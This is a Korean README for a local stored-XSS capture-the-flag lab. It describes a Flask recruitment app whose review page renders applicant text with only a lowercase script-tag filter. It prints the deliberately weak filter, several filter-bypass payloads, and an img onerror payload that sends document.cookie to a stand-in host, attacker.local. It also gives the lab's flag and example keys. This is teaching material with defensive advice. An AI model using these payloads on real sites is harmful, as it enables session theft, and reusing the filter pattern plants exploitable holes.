# Recruit Review (Stored XSS)

저장형 XSS(Stored Cross-Site Scripting)를 통해 운영진의 쿠키에 담긴 FLAG를 탈취하는 Web CTF 문제입니다.

ASC Recruit 지원서 검토 시스템에서, 지원자가 작성한 자기소개가 운영진 검토 화면에 필터링만 거친 채 그대로 출력됩니다. 이벤트 핸들러 속성을 이용해 스크립트를 실행하고, 운영진 봇이 지원서를 열 때 쿠키를 외부 수신 서버로 보내 FLAG를 획득하는 시나리오입니다.

## 실행 방법

WSL 또는 Linux 환경에서 다음 명령을 실행합니다.

```bash
sudo docker compose up -d --build
```

브라우저 접속 주소:

```text
지원서 시스템   http://127.0.0.1:18082/apply
수신 서버 로그   http://127.0.0.1:18083
```

실습 계정:

```text
아이디: guest
비밀번호: guest
```

컨테이너 상태와 로그는 다음 명령으로 확인할 수 있습니다.

```bash
sudo docker compose ps
sudo docker compose logs -f
```

서버 종료:

```bash
sudo docker compose down
```

제출한 지원서와 수신 로그는 컨테이너 내부(메모리·임시 DB)에만 저장됩니다. `docker compose down` 후 다시 실행하면 초기 상태로 돌아갑니다.

## 서비스 구성

```text
브라우저(지원자)
   │
   ▼
gateway:8080 ──▶ app:5000  (지원서 접수 · 운영진 검토 화면)
                   │
                   └──▶ bot:3000  (운영진 봇: admin 쿠키로 검토 페이지 방문)
                            │
                            ▼
                     운영진 브라우저에서 저장형 XSS 실행
                            │
                            ▼
                     attacker.local(receiver:80)  ──  쿠키 수신 로그
```

- `app`: Flask 지원서 접수 애플리케이션과 운영진 검토 화면, SQLite 데이터베이스
- `receiver`: 공격자 수신 서버(`attacker.local`). 들어온 요청을 로그로 보여 줍니다.
- `bot`: 제출된 지원서를 운영진(admin) 세션으로 열어 보는 Playwright 브라우저
- `gateway`: 지원서 시스템을 하나의 Origin으로 제공하는 Nginx

참가자에게 노출되는 포트는 지원서 시스템 `18082`와 수신 로그 열람용 `18083`입니다.

## 디렉터리 구조

```text
recruit-review/
├─ app/
│  ├─ static/
│  ├─ templates/
│  ├─ tests/
│  ├─ app.py
│  └─ Dockerfile
├─ receiver/
├─ bot/
├─ gateway/
├─ docker-compose.yaml
└─ README.md
```

## 문제 화면

- 지원자는 이름과 자기소개를 입력해 지원서를 제출합니다.
- 제출과 동시에 운영진 봇이 `/admin/review/<번호>` 검토 페이지를 엽니다.
- 자기소개는 운영진 검토 화면에 HTML로 출력됩니다.
- 서버는 "보안 필터"로 소문자 `<script>` 태그만 제거합니다.

## 취약점 구성

> 아래 내용에는 풀이 스포일러가 포함되어 있습니다.

### 1. 출력 인코딩 누락 (저장형 XSS)

지원서의 `name`과 `intro`는 `weak_filter`만 거친 뒤 템플릿에서 `|safe`로 출력됩니다.

```python
def weak_filter(value):
    return re.sub(r"<\/?script>", "", value)   # 소문자 <script> 만 제거
```

입력이 그대로 HTML로 해석되므로, 저장된 값이 운영진 화면에서 스크립트로 실행됩니다.

### 2. 필터 우회 (이벤트 핸들러 속성)

필터는 소문자 `<script>` 여는·닫는 태그 문자열만 지웁니다. 다음은 모두 통과합니다.

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<ScRiPt>alert(1)</ScRiPt>
```

브라우저는 `onerror` 속성 안의 값도 JavaScript로 실행합니다.

### 3. JavaScript로 읽을 수 있는 운영진 쿠키

운영진 봇은 `/bot-login`으로 세션을 만들 때 FLAG가 담긴 쿠키를 `HttpOnly` 없이 설정합니다. 따라서 페이지의 스크립트에서 `document.cookie`로 FLAG를 읽을 수 있습니다.

```http
POST /apply  (자기소개에 페이로드 포함)
→ bot 이 GET /bot-login?token=... 로 admin 쿠키(FLAG) 설정
→ bot 이 GET /admin/review/<번호> 방문 → onerror 실행
```

### 4. 쿠키 외부 전송

`onerror` 안에서 `document.cookie`를 공격자 수신 서버로 보냅니다.

```html
<img src=x onerror="fetch('//attacker.local/log?c='+document.cookie)">
```

운영진 쿠키가 `attacker.local` 로그에 찍히고, 그 안의 FLAG를 확인합니다.

## 전체 풀이 흐름

```text
guest / guest 로그인
→ 자기소개에 <b>태그</b> 를 넣어 출력이 HTML로 해석되는지 확인
→ <script> 가 필터로 지워지는 것 확인
→ <img src=x onerror=...> 로 필터 우회
→ onerror 안에서 fetch 로 document.cookie 를 attacker.local 로 전송
→ 지원서 제출 → 운영진 봇이 admin 쿠키로 검토 페이지 열람
→ http://127.0.0.1:18083 수신 로그에서 FLAG 확인
```

## 방어 방법

- 출력 시 HTML 인코딩(escape)을 적용해 입력을 "글자"로만 표시합니다.
- 세션·FLAG 쿠키에 `HttpOnly`를 적용해 JavaScript 접근을 막습니다.
- 응답에 Content-Security-Policy를 적용해 인라인 스크립트와 외부 전송을 제한합니다.
- 태그·문자열 블랙리스트 필터는 방어 수단이 아닙니다.

## 초기 설정값

로컬 실습용 값은 `docker-compose.yaml`에 정의되어 있습니다.

```text
FLAG=ASC{0n3rr0r_r34d5_th3_4dm1n_c00k13}
SECRET_KEY=local-development-secret
ADMIN_BOT_TOKEN=local-admin-bot-token
```

이 저장소에 포함된 계정 정보, 토큰 및 키는 취약점 실습을 위해 만든 예시 값입니다.
